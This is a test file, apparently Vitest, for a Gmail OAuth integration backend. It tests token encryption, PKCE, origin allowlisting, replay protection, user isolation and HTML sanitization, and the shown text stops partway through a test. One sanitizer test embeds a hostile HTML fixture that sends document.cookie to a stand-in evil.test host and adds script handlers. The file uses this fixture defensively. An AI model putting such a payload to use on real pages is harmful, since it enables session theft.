/**
 * ScopeWise Phase 4D — Gmail Integration Backend Security & Logic Tests
 *
 * TEST SCOPE DISTINCTION:
 * - These automated Vitest tests validate our actual shared Edge Function security,
 *   cryptography, state management, label handling, HTML sanitization, and HTTP handler
 *   modules using deterministic in-memory stores and mocked `fetch` responses for
 *   Google OAuth / Gmail endpoints.
 * - They do NOT call live Google OAuth or live Gmail APIs. Live Google OAuth tests
 *   require deployed Edge Functions, real Google Cloud credentials, and a Test User
 *   account (noting Google OAuth Testing Mode's 7-day refresh token expiration for
 *   restricted `gmail.readonly` scopes).
 */

import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import {
  bytesToBase64,
  decryptToken,
  deriveS256CodeChallenge,
  encryptToken,
  generateOAuthState,
  generatePkceCodeVerifier,
  importAes256GcmKey,
  verifyPkceCodeChallenge,
} from '../../supabase/functions/_shared/crypto';
import { loadGmailBackendEnv } from '../../supabase/functions/_shared/env';
import {
  decodeBase64UrlUtf8,
  extractSafeEmailBody,
  MAX_EMAIL_BODY_CHARS,
  sanitizeHtmlToPlainText,
} from '../../supabase/functions/_shared/gmailClient';
import {
  GMAIL_METADATA_BATCH_SIZE,
  handleGmailDisconnect,
  handleGmailMessages,
  handleGmailOAuthCallback,
  handleGmailOAuthStart,
  MAX_AVAILABLE_LABELS,
  mergeAvailableLabels,
  OAUTH_STATE_TTL_MS,
  validateLabelName,
} from '../../supabase/functions/_shared/handlers';
import {
  buildOAuthFrontendRedirectUrl,
  parseAllowedAppOrigins,
  resolveAllowlistedOrigin,
} from '../../supabase/functions/_shared/origins';
import {
  createSupabaseIntegrationStore,
  type SupabaseClientLike,
} from '../../supabase/functions/_shared/supabaseAdapter';
import type {
  AuthVerifier,
  GmailBackendEnv,
  IntegrationConnectionRow,
  IntegrationProvider,
  IntegrationStore,
  IntegrationTokenRow,
  OAuthStateRow,
} from '../../supabase/functions/_shared/types';

function makeValidBase64Key(fillByte = 0x2a): string {
  const bytes = new Uint8Array(32);
  bytes.fill(fillByte);
  return bytesToBase64(bytes);
}

function encodeBase64Url(text: string): string {
  const bytes = new TextEncoder().encode(text);
  return bytesToBase64(bytes)
    .replace(/\+/g, '-')
    .replace(/\//g, '_')
    .replace(/=+$/g, '');
}

function createInMemoryStore(): IntegrationStore & {
  oauthStates: Map<string, OAuthStateRow>;
  connections: Map<string, IntegrationConnectionRow>;
  tokens: Map<string, IntegrationTokenRow>;
} {
  const oauthStates = new Map<string, OAuthStateRow>();
  const connections = new Map<string, IntegrationConnectionRow>();
  const tokens = new Map<string, IntegrationTokenRow>();
  const key = (userId: string, provider: IntegrationProvider) =>
    `${userId}:${provider}`;

  return {
    oauthStates,
    connections,
    tokens,
    async deleteExpiredOAuthStates(nowIso) {
      const nowMs = new Date(nowIso).getTime();
      for (const [k, row] of oauthStates.entries()) {
        if (new Date(row.expires_at).getTime() < nowMs) {
          oauthStates.delete(k);
        }
      }
    },
    async insertOAuthState(row) {
      oauthStates.set(row.state, {
        ...row,
        created_at: new Date().toISOString(),
      });
    },
    async consumeOAuthState(state) {
      const existing = oauthStates.get(state) ?? null;
      if (existing) {
        oauthStates.delete(state);
      }
      return existing;
    },
    async deleteOAuthStatesForUser(userId, provider) {
      for (const [k, row] of oauthStates.entries()) {
        if (row.user_id === userId && row.provider === provider) {
          oauthStates.delete(k);
        }
      }
    },
    async getConnection(userId, provider) {
      return connections.get(key(userId, provider)) ?? null;
    },
    async upsertConnection(values) {
      const k = key(values.user_id, values.provider);
      const existing = connections.get(k);
      const nowIso = new Date().toISOString();
      const next: IntegrationConnectionRow = {
        id: existing?.id ?? `conn-${values.user_id}`,
        user_id: values.user_id,
        provider: values.provider,
        status: values.status ?? existing?.status ?? 'disconnected',
        connected_email:
          values.connected_email !== undefined
            ? values.connected_email
            : (existing?.connected_email ?? null),
        selected_label:
          values.selected_label ?? existing?.selected_label ?? 'ScopeWise',
        available_labels: values.available_labels ??
          existing?.available_labels ?? [
            'ScopeWise',
            'Client Requests',
            'New Leads',
            'Project Inquiries',
          ],
        granted_scopes:
          values.granted_scopes ?? existing?.granted_scopes ?? [],
        last_checked_at:
          values.last_checked_at !== undefined
            ? values.last_checked_at
            : (existing?.last_checked_at ?? null),
        error_message:
          values.error_message !== undefined
            ? values.error_message
            : (existing?.error_message ?? null),
        created_at: existing?.created_at ?? nowIso,
        updated_at: nowIso,
      };
      connections.set(k, next);
      return next;
    },
    async getTokenRow(userId, provider) {
      return tokens.get(key(userId, provider)) ?? null;
    },
    async upsertTokenRow(values) {
      const k = key(values.user_id, values.provider);
      const existing = tokens.get(k);
      const nowIso = new Date().toISOString();
      tokens.set(k, {
        id: existing?.id ?? `tok-${values.user_id}`,
        ...values,
        created_at: existing?.created_at ?? nowIso,
        updated_at: nowIso,
      });
    },
    async deleteTokenRow(userId, provider) {
      tokens.delete(key(userId, provider));
    },
  };
}

async function makeTestEnv(): Promise<GmailBackendEnv> {
  const rawKey = makeValidBase64Key(0x5c);
  return loadGmailBackendEnv((name) => {
    const map: Record<string, string> = {
      SUPABASE_URL: 'https://example.supabase.co',
      SUPABASE_ANON_KEY: 'sb_publishable_test',
      SUPABASE_SERVICE_ROLE_KEY: 'service_role_test_only',
      GOOGLE_CLIENT_ID: 'google-client-id.apps.googleusercontent.com',
      GOOGLE_CLIENT_SECRET: 'google-client-secret-value',
      GOOGLE_OAUTH_REDIRECT_URI:
        'https://example.supabase.co/functions/v1/gmail-oauth-callback',
      INTEGRATION_TOKEN_ENCRYPTION_KEY: rawKey,
      ALLOWED_APP_ORIGINS:
        'https://app.scopewise.test,https://preview.scopewise.test',
    };
    return map[name];
  });
}

function makeAuthVerifier(usersByJwt: Record<string, { id: string; email?: string }>): AuthVerifier {
  return {
    async getUserFromToken(jwt: string) {
      const user = usersByJwt[jwt] ?? null;
      return user
        ? { user, errorMessage: null }
        : { user: null, errorMessage: 'Invalid session JWT.' };
    },
  };
}

describe('Encryption key validation & AES-256-GCM token crypto', () => {
  it('validates Base64 32-byte encryption key and fails safely on invalid keys without leaking secrets', async () => {
    const validKey = makeValidBase64Key(0xab);
    const imported = await importAes256GcmKey(validKey);
    expect(imported.type).toBe('secret');

    const badShortKey = bytesToBase64(new Uint8Array(16).fill(0x11));
    await expect(importAes256GcmKey(badShortKey)).rejects.toThrow(
      /expected 32 decoded bytes/i
    );

    const badNonBase64 = 'not!valid!base64!secret!';
    await expect(importAes256GcmKey(badNonBase64)).rejects.toSatisfy(
      (err: unknown) => {
        const msg = err instanceof Error ? err.message : '';
        return /valid Base64/i.test(msg) && !msg.includes(badNonBase64);
      }
    );

    await expect(importAes256GcmKey('')).rejects.toThrow(
      /Missing INTEGRATION_TOKEN_ENCRYPTION_KEY/i
    );
  });

  it('encrypts and decrypts OAuth tokens with AES-256-GCM, unique IVs, and tamper detection', async () => {
    const key = await importAes256GcmKey(makeValidBase64Key(0x33));
    const wrongKey = await importAes256GcmKey(makeValidBase64Key(0x44));
    const rawAccess = 'ya29.a0AfB_test_access_token_value';

    const enc1 = await encryptToken(rawAccess, key);
    const enc2 = await encryptToken(rawAccess, key);

    expect(enc1).toMatch(/^v1:[A-Za-z0-9+/=]+:[A-Za-z0-9+/=]+$/);
    expect(enc1).not.toBe(enc2); // Unique random 12-byte IV every call
    expect(enc1).not.toContain(rawAccess);

    expect(await decryptToken(enc1, key)).toBe(rawAccess);
    expect(await decryptToken(enc2, key)).toBe(rawAccess);

    // Tampered ciphertext / tag must fail decryption
    const parts = enc1.split(':');
    const tampered = `${parts[0]}:${parts[1]}:${parts[2].slice(0, -4)}AAAA`;
    await expect(decryptToken(tampered, key)).rejects.toThrow(
      /Failed to decrypt/i
    );
    await expect(decryptToken(enc1, wrongKey)).rejects.toThrow(
      /Failed to decrypt/i
    );
  });
});

describe('PKCE & origin allowlist validation', () => {
  it('generates RFC 7636 S256 PKCE verifiers and verifies challenges', async () => {
    const verifier = generatePkceCodeVerifier();
    expect(verifier.length).toBeGreaterThanOrEqual(43);
    expect(verifier.length).toBeLessThanOrEqual(128);

    const challenge = await deriveS256CodeChallenge(verifier);
    expect(await verifyPkceCodeChallenge(verifier, challenge)).toBe(true);
    expect(await verifyPkceCodeChallenge(`${verifier}x`, challenge)).toBe(
      false
    );
  });

  it('rejects non-allowlisted origins and ensures redirect URLs never leak tokens or codes', () => {
    const allowed = parseAllowedAppOrigins(
      'https://app.scopewise.test, https://preview.scopewise.test'
    );
    expect(resolveAllowlistedOrigin('https://app.scopewise.test', allowed)).toBe(
      'https://app.scopewise.test'
    );
    expect(resolveAllowlistedOrigin('https://evil.attacker.com', allowed)).toBeNull();
    expect(
      resolveAllowlistedOrigin('https://app.scopewise.test/evil', allowed)
    ).toBeNull();

    const redirectUrl = buildOAuthFrontendRedirectUrl({
      returnOrigin: 'https://app.scopewise.test',
      allowedOrigins: allowed,
      status: 'connected',
    });
    expect(redirectUrl).toBe(
      'https://app.scopewise.test/?integration=gmail&status=connected'
    );
    expect(redirectUrl).not.toMatch(/token|code=|secret/i);

    expect(() =>
      buildOAuthFrontendRedirectUrl({
        returnOrigin: 'https://evil.attacker.com',
        allowedOrigins: allowed,
        status: 'connected',
      })
    ).toThrow(/non-allowlisted/i);
  });
});

describe('OAuth start, state validation, expiry, replay protection & callback', () => {
  it('enforces authentication on gmail-oauth-start and rejects non-allowlisted return origins', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });

    const unauthRes = await handleGmailOAuthStart(
      new Request('https://example.supabase.co/functions/v1/gmail-oauth-start', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ returnOrigin: 'https://app.scopewise.test' }),
      }),
      { env, auth, store }
    );
    expect(unauthRes.status).toBe(401);

    const badOriginRes = await handleGmailOAuthStart(
      new Request('https://example.supabase.co/functions/v1/gmail-oauth-start', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ returnOrigin: 'https://phishing.evil.example' }),
      }),
      { env, auth, store }
    );
    expect(badOriginRes.status).toBe(400);
  });

  it('generates PKCE S256 consent URL, atomically consumes state once, rejects replays & expired states', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });
    let nowMs = 1_700_000_000_000;

    const startRes = await handleGmailOAuthStart(
      new Request('https://example.supabase.co/functions/v1/gmail-oauth-start', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ returnOrigin: 'https://app.scopewise.test' }),
      }),
      { env, auth, store, now: () => nowMs }
    );

    expect(startRes.status).toBe(200);
    const { authorizationUrl } = (await startRes.json()) as {
      authorizationUrl: string;
    };
    const consentUrl = new URL(authorizationUrl);
    expect(consentUrl.searchParams.get('code_challenge_method')).toBe('S256');
    expect(consentUrl.searchParams.get('scope')).toBe(
      'openid email https://www.googleapis.com/auth/gmail.readonly'
    );
    const state = consentUrl.searchParams.get('state')!;
    const codeChallenge = consentUrl.searchParams.get('code_challenge')!;
    const storedState = store.oauthStates.get(state)!;
    expect(
      await verifyPkceCodeChallenge(storedState.code_verifier, codeChallenge)
    ).toBe(true);

    const mockFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.startsWith('https://oauth2.googleapis.com/token')) {
        return new Response(
          JSON.stringify({
            access_token: 'ya29.fresh_access',
            refresh_token: '1//0g_fresh_refresh',
            expires_in: 3600,
            scope: 'openid email https://www.googleapis.com/auth/gmail.readonly',
          }),
          { status: 200 }
        );
      }
      if (target.startsWith('https://openidconnect.googleapis.com/v1/userinfo')) {
        return new Response(
          JSON.stringify({ email: 'freelancer@studio.test' }),
          { status: 200 }
        );
      }
      return new Response('{}', { status: 404 });
    });

    const callbackUrl = `https://example.supabase.co/functions/v1/gmail-oauth-callback?state=${encodeURIComponent(state)}&code=google-auth-code-123`;
    const callbackRes = await handleGmailOAuthCallback(
      new Request(callbackUrl, { method: 'GET' }),
      { env, auth, store, fetchImpl: mockFetch, now: () => nowMs }
    );

    expect(callbackRes.status).toBe(302);
    const location = callbackRes.headers.get('Location')!;
    expect(location).toBe(
      'https://app.scopewise.test/?integration=gmail&status=connected'
    );
    expect(location).not.toContain('google-auth-code-123');
    expect(location).not.toContain('ya29.fresh_access');

    // Stored tokens are encrypted and never plaintext
    const storedToken = await store.getTokenRow('user-a', 'gmail');
    expect(storedToken).not.toBeNull();
    expect(storedToken!.access_token_encrypted).not.toContain('ya29.fresh_access');
    expect(
      await decryptToken(storedToken!.access_token_encrypted, env.encryptionKey)
    ).toBe('ya29.fresh_access');

    const storedConn = await store.getConnection('user-a', 'gmail');
    expect(storedConn?.status).toBe('connected');
    expect(storedConn?.connected_email).toBe('freelancer@studio.test');

    // Replay with the same state must fail immediately
    const replayRes = await handleGmailOAuthCallback(
      new Request(callbackUrl, { method: 'GET' }),
      { env, auth, store, fetchImpl: mockFetch, now: () => nowMs }
    );
    expect(replayRes.status).toBe(400);

    // Expired state must be rejected cleanly
    const expiredState = generateOAuthState();
    await store.insertOAuthState({
      state: expiredState,
      user_id: 'user-a',
      provider: 'gmail',
      code_verifier: generatePkceCodeVerifier(),
      return_origin: 'https://app.scopewise.test',
      expires_at: new Date(nowMs + OAUTH_STATE_TTL_MS).toISOString(),
    });
    nowMs += OAUTH_STATE_TTL_MS + 1000;
    const expiredRes = await handleGmailOAuthCallback(
      new Request(
        `https://example.supabase.co/functions/v1/gmail-oauth-callback?state=${encodeURIComponent(expiredState)}&code=abc`,
        { method: 'GET' }
      ),
      { env, auth, store, fetchImpl: mockFetch, now: () => nowMs }
    );
    expect(expiredRes.status).toBe(302);
    expect(expiredRes.headers.get('Location')).toBe(
      'https://app.scopewise.test/?integration=gmail&status=error&reason=state_expired'
    );
  });
});

describe('Cross-user isolation, expired token refresh, invalid_grant & disconnect', () => {
  it('isolates connections and tokens strictly by verified JWT user ID', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({
      'jwt-user-a': { id: 'user-a' },
      'jwt-user-b': { id: 'user-b' },
    });

    await store.upsertConnection({
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
    });
    await store.upsertTokenRow({
      user_id: 'user-a',
      provider: 'gmail',
      access_token_encrypted: await encryptToken('ya29.alice_secret', env.encryptionKey),
      refresh_token_encrypted: await encryptToken('1//alice_refresh', env.encryptionKey),
      expires_at: new Date(Date.now() + 3600_000).toISOString(),
      scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
    });

    // User B checking status or trying to pass userId in body only ever sees User B (disconnected)
    const userBStatus = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-b',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'status', userId: 'user-a' }),
      }),
      { env, auth, store }
    );
    expect(userBStatus.status).toBe(200);
    const statusJson = (await userBStatus.json()) as {
      connection: { status: string; connectedEmail: string | null };
    };
    expect(statusJson.connection.status).toBe('disconnected');
    expect(statusJson.connection.connectedEmail).toBeNull();

    // User B trying to read messages cannot touch User A's tokens
    const userBMessages = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-b',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages', userId: 'user-a' }),
      }),
      { env, auth, store }
    );
    expect(userBMessages.status).toBe(409);

    // User B disconnecting does not revoke or delete User A's Gmail connection
    await handleGmailDisconnect(
      new Request('https://example.supabase.co/functions/v1/gmail-disconnect', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-b',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ userId: 'user-a' }),
      }),
      { env, auth, store }
    );
    expect((await store.getConnection('user-a', 'gmail'))?.status).toBe(
      'connected'
    );
    expect(await store.getTokenRow('user-a', 'gmail')).not.toBeNull();
  });

  it('refreshes expired access tokens, handles missing ScopeWise label fallback, and clears tokens on invalid_grant', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });
    const nowMs = 1_700_000_000_000;

    await store.upsertConnection({
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
      selected_label: 'ScopeWise',
    });
    await store.upsertTokenRow({
      user_id: 'user-a',
      provider: 'gmail',
      access_token_encrypted: await encryptToken('ya29.expired_token', env.encryptionKey),
      refresh_token_encrypted: await encryptToken('1//valid_refresh', env.encryptionKey),
      expires_at: new Date(nowMs - 5_000).toISOString(),
      scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
    });

    const mockFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target === 'https://oauth2.googleapis.com/token') {
        return new Response(
          JSON.stringify({
            access_token: 'ya29.refreshed_token',
            expires_in: 3600,
            scope: 'openid email https://www.googleapis.com/auth/gmail.readonly',
          }),
          { status: 200 }
        );
      }
      if (target.endsWith('/users/me/labels')) {
        // Default "ScopeWise" label does not exist yet in Gmail; INBOX exists
        return new Response(
          JSON.stringify({
            labels: [{ id: 'INBOX', name: 'INBOX', type: 'system' }],
          }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({ messages: [{ id: 'msg1234' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages/msg1234')) {
        return new Response(
          JSON.stringify({
            id: 'msg1234',
            threadId: 'thr1',
            snippet: 'Need a 5 page website',
            payload: {
              headers: [
                { name: 'Subject', value: 'Website Redesign Inquiry' },
                { name: 'From', value: 'Client <client@example.com>' },
                { name: 'Date', value: 'Mon, 01 Dec 2026 10:00:00 +0000' },
              ],
            },
          }),
          { status: 200 }
        );
      }
      return new Response('{}', { status: 404 });
    });

    const listRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: mockFetch, now: () => nowMs }
    );

    expect(listRes.status).toBe(200);
    const listJson = (await listRes.json()) as {
      messages: Array<{ id: string; subject: string }>;
      fallbackUsed: boolean;
      labelExists: boolean;
      effectiveLabel: string;
      notice: string | null;
    };
    expect(listJson.labelExists).toBe(false);
    expect(listJson.fallbackUsed).toBe(true);
    expect(listJson.effectiveLabel).toBe('INBOX');
    expect(listJson.notice).toMatch(/does not exist yet/i);
    expect(listJson.messages).toHaveLength(1);
    expect(listJson.messages[0].subject).toBe('Website Redesign Inquiry');

    // Verify refreshed access token was re-encrypted while original refresh token was preserved
    const updatedToken = await store.getTokenRow('user-a', 'gmail');
    expect(
      await decryptToken(updatedToken!.access_token_encrypted, env.encryptionKey)
    ).toBe('ya29.refreshed_token');
    expect(
      await decryptToken(updatedToken!.refresh_token_encrypted!, env.encryptionKey)
    ).toBe('1//valid_refresh');

    // Now expire again and simulate Google OAuth invalid_grant (revoked or 7-day Testing expiry)
    await store.upsertTokenRow({
      ...updatedToken!,
      expires_at: new Date(nowMs - 5_000).toISOString(),
    });
    const invalidGrantFetch = vi.fn(async () => {
      return new Response(JSON.stringify({ error: 'invalid_grant' }), {
        status: 400,
      });
    });

    const failedRefreshRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: invalidGrantFetch, now: () => nowMs }
    );

    expect(failedRefreshRes.status).toBe(401);
    const failedRefreshJson = (await failedRefreshRes.json()) as {
      reconnectRequired?: boolean;
    };
    expect(failedRefreshJson.reconnectRequired).toBe(true);
    expect(await store.getTokenRow('user-a', 'gmail')).toBeNull();
    expect((await store.getConnection('user-a', 'gmail'))?.status).toBe('error');
  });

  it('revokes Google token, deletes stored tokens & states, and resets connection on disconnect', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });

    await store.upsertConnection({
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
    });
    await store.upsertTokenRow({
      user_id: 'user-a',
      provider: 'gmail',
      access_token_encrypted: await encryptToken('ya29.access', env.encryptionKey),
      refresh_token_encrypted: await encryptToken('1//refresh_to_revoke', env.encryptionKey),
      expires_at: new Date(Date.now() + 3600_000).toISOString(),
      scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
    });
    await store.insertOAuthState({
      state: 'pending-state-user-a',
      user_id: 'user-a',
      provider: 'gmail',
      code_verifier: generatePkceCodeVerifier(),
      return_origin: 'https://app.scopewise.test',
      expires_at: new Date(Date.now() + 60_000).toISOString(),
    });

    const revokeMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      expect(String(input)).toBe('https://oauth2.googleapis.com/revoke');
      expect(String(init?.body)).toContain(
        encodeURIComponent('1//refresh_to_revoke')
      );
      return new Response('', { status: 200 });
    });

    const res = await handleGmailDisconnect(
      new Request('https://example.supabase.co/functions/v1/gmail-disconnect', {
        method: 'POST',
        headers: { Authorization: 'Bearer jwt-user-a' },
      }),
      { env, auth, store, fetchImpl: revokeMock }
    );

    expect(res.status).toBe(200);
    const json = (await res.json()) as {
      disconnected: boolean;
      revokedAtGoogle: boolean;
      connection: { status: string; connectedEmail: string | null };
    };
    expect(json.disconnected).toBe(true);
    expect(json.revokedAtGoogle).toBe(true);
    expect(json.connection.status).toBe('disconnected');
    expect(json.connection.connectedEmail).toBeNull();
    expect(await store.getTokenRow('user-a', 'gmail')).toBeNull();
    expect(store.oauthStates.has('pending-state-user-a')).toBe(false);
  });
});

describe('Email MIME extraction, HTML sanitization & 30,000-char limit', () => {
  it('prefers text/plain MIME part over text/html and caps output at 30,000 chars', () => {
    const plain = 'Hi, we need a 5-page website with a blog and contact form.';
    const result = extractSafeEmailBody({
      id: 'm1',
      payload: {
        mimeType: 'multipart/alternative',
        parts: [
          {
            mimeType: 'text/plain',
            body: { data: encodeBase64Url(plain) },
          },
          {
            mimeType: 'text/html',
            body: {
              data: encodeBase64Url(
                '<html><body><script>alert(1)</script><p>HTML version</p></body></html>'
              ),
            },
          },
        ],
      },
    });
    expect(result.body).toBe(plain);
    expect(result.bodyTruncated).toBe(false);

    const hugePlain = 'A'.repeat(MAX_EMAIL_BODY_CHARS + 500);
    const truncated = extractSafeEmailBody({
      id: 'm2',
      payload: {
        mimeType: 'text/plain',
        body: { data: encodeBase64Url(hugePlain) },
      },
    });
    expect(truncated.body).toHaveLength(MAX_EMAIL_BODY_CHARS);
    expect(truncated.bodyTruncated).toBe(true);
  });

  it('strips script, style, iframe, SVG, and unsafe HTML markup when falling back to text/html', () => {
    const maliciousHtml = `
      <html>
        <head><style>body { color: red; }</style></head>
        <body>
          <!-- secret comment -->
          <script>fetch('https://evil.test/?c=' + document.cookie)</script>
          <iframe src="https://evil.test"></iframe>
          <svg onload="alert(1)"><circle /></svg>
          <p onclick="alert(2)">Hello, please build an <strong>online booking</strong> portal.</p>
          <p>Budget is &lt;$5,000&gt; &amp; timeline is 3 weeks.</p>
        </body>
      </html>
    `;
    const clean = sanitizeHtmlToPlainText(maliciousHtml);
    expect(clean).not.toMatch(/<script|alert\(|document\.cookie|<iframe|<svg|<style/i);
    expect(clean).toContain('Hello, please build an online booking portal.');
    expect(clean).toContain('Budget is <$5,000> & timeline is 3 weeks.');
  });

  it('decodes whitespace/newline-wrapped Base64URL and ignores malformed MIME payloads safely', () => {
    const wrapped = encodeBase64Url('ScopeWise brief request').replace(
      /(.{8})/g,
      '$1\r\n'
    );
    expect(decodeBase64UrlUtf8(wrapped)).toBe('ScopeWise brief request');

    expect(decodeBase64UrlUtf8('%%%not-valid-base64%%%')).toBe('');
    expect(decodeBase64UrlUtf8('abcde')).toBe(''); // mod 4 === 1 invalid length

    const extracted = extractSafeEmailBody({
      id: 'malformed-mime',
      snippet: 'Fallback snippet text',
      payload: {
        mimeType: 'multipart/alternative',
        parts: [
          null as unknown as { mimeType: string },
          { mimeType: 'text/plain', body: { data: '!!!corrupt!!!' } },
          {
            mimeType: 'text/html',
            body: {
              data: encodeBase64Url('<p>Valid HTML fallback</p>'),
            },
          },
        ],
      },
    });
    expect(extracted.body).toBe('Valid HTML fallback');
    expect(extracted.bodyTruncated).toBe(false);
  });
});

describe('Audit remediation checks: gateway config, DB migration privileges, 401 revocation, partial updates, label safety & batching', () => {
  it('verifies supabase/config.toml sets verify_jwt = false only for gmail-oauth-callback and true for authenticated endpoints', () => {
    const configPath = path.resolve(process.cwd(), 'supabase/config.toml');
    const configContent = fs.readFileSync(configPath, 'utf8');

    expect(configContent).toMatch(
      /\[functions\.gmail-oauth-callback\]\s*verify_jwt\s*=\s*false/
    );
    expect(configContent).toMatch(
      /\[functions\.gmail-oauth-start\]\s*verify_jwt\s*=\s*true/
    );
    expect(configContent).toMatch(
      /\[functions\.gmail-messages\]\s*verify_jwt\s*=\s*true/
    );
    expect(configContent).toMatch(
      /\[functions\.gmail-disconnect\]\s*verify_jwt\s*=\s*true/
    );
  });

  it('allows gmail-oauth-callback without a Supabase JWT when OAuth state is valid', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({});
    const verifier = generatePkceCodeVerifier();
    const state = generateOAuthState();

    await store.insertOAuthState({
      state,
      user_id: 'user-no-jwt',
      provider: 'gmail',
      code_verifier: verifier,
      return_origin: 'https://app.scopewise.test',
      expires_at: new Date(Date.now() + OAUTH_STATE_TTL_MS).toISOString(),
    });

    const mockFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.startsWith('https://oauth2.googleapis.com/token')) {
        return new Response(
          JSON.stringify({
            access_token: 'ya29.callback_ok',
            refresh_token: '1//callback_refresh',
            expires_in: 3600,
            scope: 'openid email https://www.googleapis.com/auth/gmail.readonly',
          }),
          { status: 200 }
        );
      }
      if (target.startsWith('https://openidconnect.googleapis.com/v1/userinfo')) {
        return new Response(JSON.stringify({ email: 'nojwt@studio.test' }), {
          status: 200,
        });
      }
      return new Response('{}', { status: 404 });
    });

    // No Authorization header (browser redirect from Google)
    const callbackRes = await handleGmailOAuthCallback(
      new Request(
        `https://example.supabase.co/functions/v1/gmail-oauth-callback?state=${encodeURIComponent(state)}&code=auth-code-xyz`,
        { method: 'GET' }
      ),
      { env, auth, store, fetchImpl: mockFetch }
    );

    expect(callbackRes.status).toBe(302);
    expect(callbackRes.headers.get('Location')).toBe(
      'https://app.scopewise.test/?integration=gmail&status=connected'
    );
    expect((await store.getConnection('user-no-jwt', 'gmail'))?.status).toBe(
      'connected'
    );
  });

  it('verifies migration SQL privilege revocations, service_role grants, RLS policies, signature check, and non-duplicate indexes', () => {
    const sqlPath = path.resolve(
      process.cwd(),
      'supabase/migrations/202612070001_add_gmail_integration_tables.sql'
    );
    const sql = fs.readFileSync(sqlPath, 'utf8');

    // Signature check on set_updated_at()
    expect(sql).toMatch(/p\.pronargs\s*=\s*0/);
    expect(sql).toMatch(/p\.prorettype\s*=\s*'trigger'::regtype/);

    // Explicit privilege revocations & grants
    expect(sql).toMatch(
      /REVOKE ALL ON TABLE public\.integration_connections FROM PUBLIC, anon, authenticated;/
    );
    expect(sql).toMatch(
      /GRANT SELECT ON TABLE public\.integration_connections TO authenticated;/
    );
    expect(sql).toMatch(
      /GRANT ALL ON TABLE public\.integration_connections TO service_role;/
    );

    expect(sql).toMatch(
      /REVOKE ALL ON TABLE public\.integration_tokens FROM PUBLIC, anon, authenticated;/
    );
    expect(sql).toMatch(
      /GRANT ALL ON TABLE public\.integration_tokens TO service_role;/
    );

    expect(sql).toMatch(
      /REVOKE ALL ON TABLE public\.oauth_states FROM PUBLIC, anon, authenticated;/
    );
    expect(sql).toMatch(/GRANT ALL ON TABLE public\.oauth_states TO service_role;/);

    // RLS enabled on all 3 tables & zero policies for integration_tokens / oauth_states
    expect(sql).toMatch(/ALTER TABLE public\.integration_connections ENABLE ROW LEVEL SECURITY;/);
    expect(sql).toMatch(/ALTER TABLE public\.integration_tokens ENABLE ROW LEVEL SECURITY;/);
    expect(sql).toMatch(/ALTER TABLE public\.oauth_states ENABLE ROW LEVEL SECURITY;/);
    expect(sql).not.toMatch(/CREATE POLICY[^;]*ON public\.integration_tokens/i);
    expect(sql).not.toMatch(/CREATE POLICY[^;]*ON public\.oauth_states/i);

    // Duplicate indexes removed while oauth_states indexes remain
    expect(sql).not.toMatch(/integration_connections_user_provider_idx/);
    expect(sql).not.toMatch(/integration_tokens_user_provider_idx/);
    expect(sql).toMatch(/oauth_states_user_provider_idx/);
    expect(sql).toMatch(/oauth_states_expires_at_idx/);
  });

  it('cleans up revoked token and marks only the affected user connection as error on mid-session Google 401 without clearing unrelated errors', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({
      'jwt-user-a': { id: 'user-a' },
      'jwt-user-b': { id: 'user-b' },
    });
    const nowMs = 1_700_000_000_000;

    for (const uid of ['user-a', 'user-b']) {
      await store.upsertConnection({
        user_id: uid,
        provider: 'gmail',
        status: 'connected',
        connected_email: `${uid}@studio.test`,
      });
